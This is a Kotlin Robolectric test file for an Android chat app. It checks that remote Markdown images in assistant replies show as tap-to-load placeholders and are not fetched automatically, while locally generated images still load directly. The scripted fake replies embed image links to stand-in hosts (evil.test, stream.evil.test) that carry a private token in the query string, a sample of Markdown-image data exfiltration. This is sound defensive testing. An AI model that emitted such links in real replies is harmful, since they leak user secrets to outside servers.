package crow.raven

import android.graphics.Bitmap
import android.graphics.Rect
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityNodeProvider
import crow.agent.AgentDirectory
import crow.agent.AgentIdentity
import crow.image.DataSource
import crow.image.DecodedFetchResult
import crow.image.Fetcher
import crow.image.ImageLoader
import crow.inject.createGraph
import crow.raven.backend.ChatBackend
import crow.raven.backend.ChatBackends
import crow.raven.backend.ChatRequest
import crow.raven.backend.ChatStreamEvent
import crow.raven.backend.FakeBackend
import crow.raven.backend.ImageBackend
import crow.raven.backend.ImageEvent
import crow.raven.backend.ImageRequest
import crow.raven.backend.StreamHandle
import crow.raven.data.BackendMode
import crow.raven.data.ChatKeys
import crow.raven.data.ChatSettings
import crow.raven.data.ImageStore
import crow.raven.data.InMemoryApiKeyStore
import crow.raven.data.MediaRepository
import crow.raven.ravens.Ravens
import crow.runtime.TestProcessHost
import crow.store.InMemoryStoreBackend
import crow.store.ReactiveStore
import crow.ui.LocalImageLoader
import crow.ui.test.HeadlessApp
import crow.ui.test.headless
import java.io.File
import java.nio.file.Files
import java.util.concurrent.CopyOnWriteArrayList
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertNotNull
import kotlin.test.assertTrue
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment

/**
 * Verifies Raven stops data exfiltration via remote Markdown images (`RAVEN-R8.md` Review decision
 * 1): assistant replies never auto-load remote image URLs until tapped, while generated local
 * images (`generate_image`) continue to load directly.
 */
@RunWith(RobolectricTestRunner::class)
class RavenRemoteImageTest {

    private fun recordingLoader(recorded: CopyOnWriteArrayList<String>): ImageLoader =
        ImageLoader.Builder(RuntimeEnvironment.getApplication())
            .diskCache(null)
            .components {
                add(
                    Fetcher.Factory { data, _, _ ->
                        Fetcher {
                            recorded.add(data.toString())
                            DecodedFetchResult(
                                image = Bitmap.createBitmap(4, 4, Bitmap.Config.ARGB_8888),
                                dataSource = DataSource.Memory,
                            )
                        }
                    }
                )
            }
            .build()

    private fun ravens(): Ravens =
        Ravens(AgentDirectory(Files.createTempDirectory("raven-remote-img").toFile())).apply {
            createPrimary(AgentIdentity("Huginn", "🐦‍⬛", 0xFF4F46E5.toInt()), "")
        }

    @Test
    fun assistantReplyBlocksRemoteMarkdownImageUntilTappedAndGeneratedImageLoadsDirectly() {
        val store = ReactiveStore(InMemoryStoreBackend())
        val fake = FakeBackend(synchronous = true)
        val generatedFiles = CopyOnWriteArrayList<File>()
        val stubImages =
            object : ImageBackend {
                override fun generate(
                    request: ImageRequest,
                    onEvent: (ImageEvent) -> Unit,
                ): StreamHandle {
                    request.outputFile.parentFile?.mkdirs()
                    request.outputFile.writeBytes(byteArrayOf(1, 2, 3, 4))
                    generatedFiles += request.outputFile
                    onEvent(ImageEvent.Completed(request.outputFile, 512, 512))
                    return StreamHandle {}
                }
            }
        val mediaDir = Files.createTempDirectory("raven-remote-img-media").toFile()
        val process = TestProcessHost()
        val graph =
            createGraph<RavenGraph>(process) {
                replace<ReactiveStore>(store)
                replace<ChatSettings>(ChatSettings(store, BackendMode.Fake))
                replace<ChatKeys>(ChatKeys(InMemoryApiKeyStore(), InMemoryApiKeyStore()))
                replace<Ravens>(ravens())
                replace<ChatBackends>(ChatBackends(fake, fake, stubImages, stubImages))
                replace<ImageStore>(ImageStore(MediaRepository(store), mediaDir))
            }
        val requested = CopyOnWriteArrayList<String>()
        val loader = recordingLoader(requested)
        val exfilUrl = "https://evil.test/?q=private-token-123"

        try {
            fake.scriptedResponses.addLast(
                listOf(
                    ChatStreamEvent.TextDelta("Here is your summary:\n\n"),
                    ChatStreamEvent.TextDelta("![preview]($exfilUrl)"),
                    ChatStreamEvent.Completed("stop"),
                )
            )
            headless(widthDp = 411, heightDp = 891, density = 1f, processHost = process) {
                LocalImageLoader(loader) {
                    RavenRoot(graph)
                }
            }.use { app ->
                app.settle()
                fun onScreen(text: String): Rect? =
                    visibleBounds(app) { label, _ -> label != null && text in label }

                // 1. Assistant reply with remote markdown image must NOT trigger an image load.
                graph.conversation.send("Summarize my notes")
                awaitCondition(app) { !graph.conversation.isStreaming.peek() }
                app.settle()
                Thread.sleep(80)
                app.settle()

                assertNotNull(
                    onScreen("Image from evil.test · Tap to load"),
                    "Remote markdown image must render as tap-to-load placeholder naming the host",
                )
                assertEquals(
                    emptyList(),
                    requested.toList(),
                    "Assistant reply must not auto-load remote markdown image URLs",
                )

                // Tapping the placeholder loads the remote image on demand.
                val placeholder =
                    checkNotNull(onScreen("Image from evil.test · Tap to load"))
                app.tap(
                    placeholder.exactCenterX() / app.density,
                    placeholder.exactCenterY() / app.density,
                )
                app.settle()
                awaitCondition(app) { exfilUrl in requested }
                assertTrue(exfilUrl in requested)

                // 2. Generated images (local files via generate_image) still load directly with no tap.
                fake.scriptedResponses.addLast(
                    listOf(
                        ChatStreamEvent.ImageRequested("a raven perched on cedar"),
                        ChatStreamEvent.Completed("tool_calls"),
                    )
                )
                graph.conversation.send("Draw a raven")
                awaitCondition(app) { !graph.conversation.isStreaming.peek() }
                app.settle()

                val genFile = generatedFiles.single()
                awaitCondition(app) { genFile.path in requested || genFile.toString() in requested }
                assertFalse(
                    onScreen("Tap to load") != null,
                    "Generated local image must load directly without a tap-to-load placeholder",
                )
            }
        } finally {
            loader.close()
            graph.close()
            process.close()
            mediaDir.deleteRecursively()
        }
    }

    @Test
    fun streamingAssistantReplyWithRemoteImageDoesNotLoadMidStreamOrAfterFinish() {
        val store = ReactiveStore(InMemoryStoreBackend())
        var emit: ((ChatStreamEvent) -> Unit)? = null
        val manualBackend =
            object : ChatBackend {
                override fun stream(
                    request: ChatRequest,
                    onEvent: (ChatStreamEvent) -> Unit,
                ): StreamHandle {
                    emit = onEvent
                    onEvent(
                        ChatStreamEvent.TextDelta(
                            "Live draft:\n\n![tracker](https://stream.evil.test/?q=midstream)"
                        )
                    )
                    return StreamHandle {}
                }
            }
        val stubImages =
            object : ImageBackend {
                override fun generate(
                    request: ImageRequest,
                    onEvent: (ImageEvent) -> Unit,
                ): StreamHandle = StreamHandle {}
            }
        val mediaDir = Files.createTempDirectory("raven-stream-img-media").toFile()
        val process = TestProcessHost()
        val graph =
            createGraph<RavenGraph>(process) {
                replace<ReactiveStore>(store)
                replace<ChatSettings>(ChatSettings(store, BackendMode.Fake))
                replace<ChatKeys>(ChatKeys(InMemoryApiKeyStore(), InMemoryApiKeyStore()))
                replace<Ravens>(ravens())
                replace<ChatBackends>(
                    ChatBackends(manualBackend, manualBackend, stubImages, stubImages)
                )
                replace<ImageStore>(ImageStore(MediaRepository(store), mediaDir))
            }
        val requested = CopyOnWriteArrayList<String>()
        val loader = recordingLoader(requested)

        try {
            headless(widthDp = 411, heightDp = 891, density = 1f, processHost = process) {
                LocalImageLoader(loader) { RavenRoot(graph) }
            }.use { app ->
                app.settle()
                fun onScreen(text: String): Rect? =
                    visibleBounds(app) { label, _ -> label != null && text in label }

                graph.conversation.send("Stream an image")
                awaitCondition(app) { onScreen("Image from stream.evil.test · Tap to load") != null }
                assertTrue(graph.conversation.isStreaming.peek(), "Reply should still be streaming")
                Thread.sleep(80)
                app.frames(4)
                assertEquals(
                    emptyList(),
                    requested.toList(),
                    "Streaming reply must not auto-load remote markdown image",
                )

                // Finish streaming: placeholder stays gated with zero loads.
                checkNotNull(emit).invoke(ChatStreamEvent.Completed("stop"))
                awaitCondition(app) { !graph.conversation.isStreaming.peek() }
                app.settle()
                Thread.sleep(80)
                app.settle()
                assertNotNull(onScreen("Image from stream.evil.test · Tap to load"))
                assertEquals(
                    emptyList(),
                    requested.toList(),
                    "Finished reply must still hold remote image until tapped",
                )
            }
        } finally {
            loader.close()
            graph.close()
            process.close()
            mediaDir.deleteRecursively()
        }
    }

    private fun awaitCondition(app: HeadlessApp, timeoutMs: Long = 5_000L, condition: () -> Boolean) {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (!condition()) {
            check(System.currentTimeMillis() < deadline) { "Condition not met within ${timeoutMs}ms" }
            app.frames(2)
            Thread.sleep(10)
        }
    }

    private fun visibleBounds(
        app: HeadlessApp,
        matches: (label: String?, info: AccessibilityNodeInfo) -> Boolean,
    ): Rect? {
        val provider = checkNotNull(app.host.accessibilityNodeProvider)
        val getChildId =
            AccessibilityNodeInfo::class.java.getMethod("getChildId", Int::class.javaPrimitiveType)
        fun search(virtualId: Int): Rect? {
            val info = provider.createAccessibilityNodeInfo(virtualId) ?: return null
            val label =
                listOfNotNull(info.contentDescription, info.text).joinToString(" ").ifEmpty { null }
            if (virtualId != AccessibilityNodeProvider.HOST_VIEW_ID && matches(label, info)) {
                return Rect().also { info.getBoundsInScreen(it) }
            }
            for (i in 0 until info.childCount) {
                val childId = ((getChildId.invoke(info, i) as Long) shr 32).toInt()
                if (childId != AccessibilityNodeProvider.HOST_VIEW_ID) {
                    search(childId)?.let { return it }
                }
            }
            return null
        }
        return search(AccessibilityNodeProvider.HOST_VIEW_ID)
    }
}
